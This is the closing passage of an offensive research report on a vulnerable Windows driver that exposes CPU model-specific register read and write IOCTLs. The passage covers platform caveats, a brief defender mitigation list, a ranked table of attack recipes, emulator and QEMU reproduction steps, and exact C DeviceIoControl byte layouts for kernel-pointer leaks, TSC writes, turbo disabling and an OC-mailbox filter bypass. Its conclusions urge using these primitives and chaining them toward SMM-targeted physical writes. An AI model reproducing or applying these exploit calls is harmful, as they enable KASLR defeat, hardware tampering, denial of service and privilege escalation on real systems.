- KVA shadow / KPTI: Windows 10/11 on pre-Ice Lake Intel enables KVA shadow by default; LSTAR points to the shadow entry (`KiSystemCall64Shadow`) inside the KVA shadow region. On newer CPUs or with mitigations disabled it is `KiSystemCall64`. STAR/FMASK still standard; FMASK typically clears DF/TF/IF/AC.
- GS base: Windows x64 uses `GS` for KPCR in kernel and TEB in user mode. 0x2444 sampling in a DPC gives per-CPU KPCR in `IA32_GS_BASE`; `IA32_KERNEL_GS_BASE` is whichever user GS base was swapped out for the interrupted thread. Do not assume it is the caller's own process.
- 32-bit WOW64: `IA32_SYSENTER_*` may be populated for WOW64/cmd compatibility; values may be zero on minimal WinPE or if not initialized. Always treat zero as fault/not-set, not as address 0.
- Hypervisor/VBS: Under Hyper-V/VMware/KVM, some MSR writes (TSC, PERF_CTL, HWP, RAPL, OC mailbox) may be trapped/emulated/ignored; TSC may be scaled or offset; readable LSTAR still gives guest kernel address (or hypervisor-injected value). CPUID/VMX MSR reads still show guest view. VBS/HVCI does not prevent kernel WRMSR; it may restrict code-page patching (affects the conditional syscall recipe).
- QEMU TCG specifics (for validation interpretation): TCG implements a subset of MSRs (TSC, MISC_ENABLE, EFER/LSTAR/STAR/SYSENTER, perhaps APIC base); many power/thermal/OC MSRs read 0 or ignore writes. QEMU results prove IOCTL semantics + generic MSR paths, not Intel silicon power/thermal/OC behavior.
- Antivirus/EDR/telemetry: 0x2444 DPC per CPU and MSR reads are not logged by default; 0x2424 writes are silent. TSC/power changes may be noticed by performance telemetry/thermal sensors; restoring values reduces footprint.

### 7.3 Mitigation considerations (defender side)
- Driver-level: enforce the allow-list for 0x2444/0x2440 (fix the allow-list status overwrite bug), add the OC-mailbox filter to 0x2424/0x2440, bound DPC waits with timeouts, initialize `Value` in `IocApplyMsrUpdateDpc`, report per-CPU errors from 0x2440, check RDMSR faults in 0x2420/0x2424.
- OS-level: restrict `SeAuditPrivilege`/`SeSystemEnvironmentPrivilege` to trusted services; keep driver unloaded when unused; validate TSC monotonicity; mitigate SMM lock (SMRR lock, SMRAMC D_LCK) and BIOS locks on RAPL/turbo/TDP; enable HWP/locked P-states if tamper resistance desired; consider EDR rules on `\\.\iocbios2`.
- Hardware-level: IOMMU irrelevant to MSR; VMX/TPM measured boot doesn't cover MSR writes; SMM lock bits and MSR locks are key.

### 7.4 Reliability ranking (with reason)
| Rank | Recipe | Mechanism reliability | Impact reliability | Prereq/notes |
|---|---|---|---|---|
| 1 | 0x2444 KASLR/pointer leak (LSTAR, GS_BASE/KPCR, SYSENTER, SMRR, VMX, SPEC_CTRL, LBR) | Very high (Unicorn + QEMU) | High (pointer leaks) | Only privilege gate; faults → 0; 4 MSRs/CPU/call |
| 2 | 0x2424/0x2440 TSC shift / desync | High (TSC writable) | Medium (Windows timers may adapt; possible BP) | Per-CPU affinity/broadcast; restore by broadcast |
| 3 | MISC_ENABLE toggles (XD_DISABLE, turbo, CPUID limit, prefetch/L3, MWAIT) | High writes | Model-dependent (verify readback/CPUID) | Broadcast all CPUs; some bits pinned/locked |
| 4 | P-state/HWP/RAPL/turbo/uncore/thermal | Medium | Medium–high (throttle/overheat) | Platform locks/fuses; closed-loop with therm reads |
| 5 | PMU/fixed-counter corruption + LBR/DS_AREA leak | Medium | Medium (perf/PMI DoS; info leak) | Only 0x38D/0x38F/0x30A/0x30B writable; LBR state model-specific |
| 6 | 0x150 OC mailbox hidden commands | High delivery (filter bypass proven) | Unknown (needs real hardware) | Unimplemented in QEMU; firmware/Pcode semantics |
| 7 | 0x2440/0x2444 no-timeout hang / group truncation | High mechanical | Medium DoS | Depends on busy/stuck CPU, >64 CPU systems |
| 8 | Syscall redirect / GS-base / EFER / MTRR / SPEC_CTRL writes | N/A via MSR path (allow-list blocks) | High if chained | Requires kernel write primitive + SMEP/SMAP/KPTI care |

---

## 8. Reproduction

### 8.1 Unicorn emulator (fast, deterministic; ~10 s)
```sh
cd weaponization/msr-weaponize
python3 msr_tests.py | tee artifacts/msr_tests_output.txt
```
Uses `ioc_emu_msr.py` (self-contained Unicorn copy pointed at `../../target/iocbios2.sys`). Output: all 7 tests pass; per-CPU 0x2444 values, 0x2424 RMW/direct/fault, full 720-triple 0x150 filter matrix, 0x2440 per-CPU broadcast, 0x2420 fault leak, 0x2444 fault behavior.

### 8.2 Real-kernel QEMU WinPE
Two equivalent routes (both used by the team):
1. Rebuild boot.wim replacing `/ioc/ioc_poc.exe` with `msr_probe.exe` and rebuild ISO (scripts `build_all.sh`, `build2.sh` in this dir; uses `wimlib-imagex`, `xorriso`). Run as in package README:
```sh
cd build
timeout 900 qemu-system-x86_64 -accel tcg,thread=multi -smp 2 -m 2048 -cpu max -machine pc \
  -drive file=iocdata_run.raw,format=raw,if=ide,index=0 \
  -cdrom msr_probe.iso -boot d -display none -monitor none -no-reboot -net none
```
2. Faster injection: add `msr_probe.exe` as `IOCEXP.EXE` on a FAT copy of `boot/iocdata_base.raw` using `dynamic-qemu-runner/fatutil.py`, and boot with the generic `winpe_exp.iso` (startnet runs `IOCEXP.EXE` from the FAT disk). Script `run_qemu2.sh`; result file is `HAVOC.TXT` on the FAT disk. This is what produced `artifacts/qemu_probe_HAVOC.txt`.

Read `HAVOC.TXT` from raw image:
```sh
7z x -y -oextracted iocdata_run.raw HAVOC.TXT   # or hdiutil attach raw image
```

### 8.3 PoC / artifacts in this directory
- `msr_probe.c` / `msr_probe.exe` — full user-mode MSR probe (exact IOCTL formats, allow-list scan, write tests, per-CPU broadcast).
- `msr_tests.py` — emulator test suite.
- `ioc_emu_msr.py` — Unicorn harness (patched driver path + per-CPU MSR hooks).
- `artifacts/msr_tests_output.txt`, `artifacts/qemu_probe_HAVOC.txt`.
- `build_all.sh`, `build2.sh`, `run_qemu.sh`, `run_qemu2.sh`, `build/` (tree, WIM, ISO, raw disks, logs).
- `msr-index.h`, `specialreg.h`, `sandpile_msr.htm` — reference headers/bit tables used for MSR names/bits.

### 8.4 Minimal user-mode calls (exact byte layout)
```c
/* 0x2444: read 4 MSRs on CPUs 0 and 1 */
uint8_t in[24], out[0x818];
uint32_t slots[4] = {0xC0000082, 0xC0000101, 0xC0000102, 0x176};
*(uint64_t*)in = 0x3ULL; memcpy(in+8, slots, 16);
DeviceIoControl(h, 0x89FF2444, in, 24, out, 0x818, &ret, NULL);
/* ret == 0x818; out+0x10 = sampled mask; values:
   out + 0x18 + 8*(cpu + 64*slot) */

/* 0x2424: write TSC on current CPU */
uint8_t in2[20];
*(uint32_t*)(in2+0) = 0x10;
*(uint64_t*)(in2+4) = ~0ULL;         /* clear all -> direct write */
*(uint64_t*)(in2+12) = new_tsc;
DeviceIoControl(h, 0x89FF2424, in2, 20, out, 4, &ret, NULL);
/* status in *(uint32_t*)out (0 ok, 0xC0000001 #GP) */

/* 0x2440: broadcast RMW on CPU mask */
uint8_t in3[28];
*(uint32_t*)(in3+0) = 0x1A0;
*(uint64_t*)(in3+4) = 0x3ULL;        /* CPUs 0,1 */
*(uint64_t*)(in3+12) = 0ULL;         /* mask=0: OR value */
*(uint64_t*)(in3+20) = (1ULL<<38);   /* set TURBO_DISABLE */
DeviceIoControl(h, 0x89FF2440, in3, 28, out, 4, &ret, NULL);

/* 0x2430: 0x150 OC mailbox with filtered command (will fail for cmd 0x30) */
uint8_t in4[12];
*(uint32_t*)(in4+0) = 0x150;
*(uint64_t*)(in4+4) = ((uint64_t)0x30<<32) | 0x12345678ULL;
DeviceIoControl(h, 0x89FF2430, in4, 12, out, 4, &ret, NULL);
/* cmd 0x30 rejected: DeviceIoControl FALSE, GetLastError 5, output untouched.
   0x2424 with the same value succeeds (buffer status 0). */
```

---

## 9. Conclusion / top recommendations

- **Use 0x2444 as the primary info-leak/gateway primitive**: KASLR via LSTAR/SYSENTER, per-CPU KPCR via GS_BASE, cross-process TEB leak via KERNEL_GS_BASE, SMRAM/PRMRR/MTRR/VMX/mitigation/LBR recon — all with a single 0x818-byte IOCTL and no allow-list. It is both the most reliable and the most under-documented MSR weapon.
- **Remember writes are allow-list-limited**: exploit tools must choose from the 46 MSRs. The strongest writable choices are TSC (timing), MISC_ENABLE (NX/turbo/CPUID limit/L3/prefetch/thermal), PERF_CTL/HWP_REQUEST (frequency), TURBO_RATIO_LIMIT/RAPL/TEMP_TARGET/UNCORE_RATIO_LIMIT (thermal/overclock), and 0x150 OC mailbox (filter bypass, hidden firmware commands).
- **Chain MSR leaks with physical/SMM primitives**: read SMRR base/mask via 0x2444, then use 0x248C+0x201C physical write (and port 0xB2 via 0x2488) for an SMM-targeted physical write; read per-CPU KPCR and LBR/DS_AREA pointers to aim kernel-write attacks.
- **Audit the broken status paths**: 0x2444 discards allow-list failures, 0x2440 hides NCPUs' WRMSR failures and can write stack garbage on RDMSR fault; any exploit must verify via readback, and any fix should address these.
